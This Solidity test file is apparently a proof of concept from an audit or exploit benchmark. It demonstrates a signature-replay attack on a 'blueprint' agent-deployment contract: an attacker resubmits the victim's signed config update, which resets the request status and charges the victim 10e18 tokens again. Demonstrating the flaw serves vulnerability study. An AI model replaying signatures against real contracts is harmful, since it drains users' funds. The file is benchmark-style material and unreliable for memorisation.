// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(alice);
        (bytes32 pid, bytes32 requestID) = _createAgent(alice);
        bytes memory sig = _firstUpdate(alice, pid, requestID);
        _submitProof(pid, requestID);

        uint256 balBefore = mockToken.balanceOf(alice);
        uint256 statusBefore = _getStatus(requestID);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, "config1", sig);

        uint256 statusAfter = _getStatus(requestID);
        uint256 balAfter = mockToken.balanceOf(alice);

        assertEq(statusBefore, 5, "status not GeneratedProof");
        assertEq(statusAfter, 2, "status not reset to Pickup");
        assertEq(balBefore - balAfter, 10e18, "victim did not pay replay cost");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address alice) private returns (bytes32 pid, bytes32 requestID) {
        pid = keccak256(bytes("project1"));
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(pid, "base64Proposal", workerAddress, "serverURL", address(mockToken));
    }

    function _firstUpdate(address alice, bytes32 pid, bytes32 requestID) private returns (bytes memory sig) {
        string memory config = "config1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
    }

    function _submitProof(bytes32 pid, bytes32 requestID) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof1");
    }

    function _getStatus(bytes32 requestID) private view returns (uint256 status) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (status, ) = abi.decode(data, (uint256, address));
    }
}
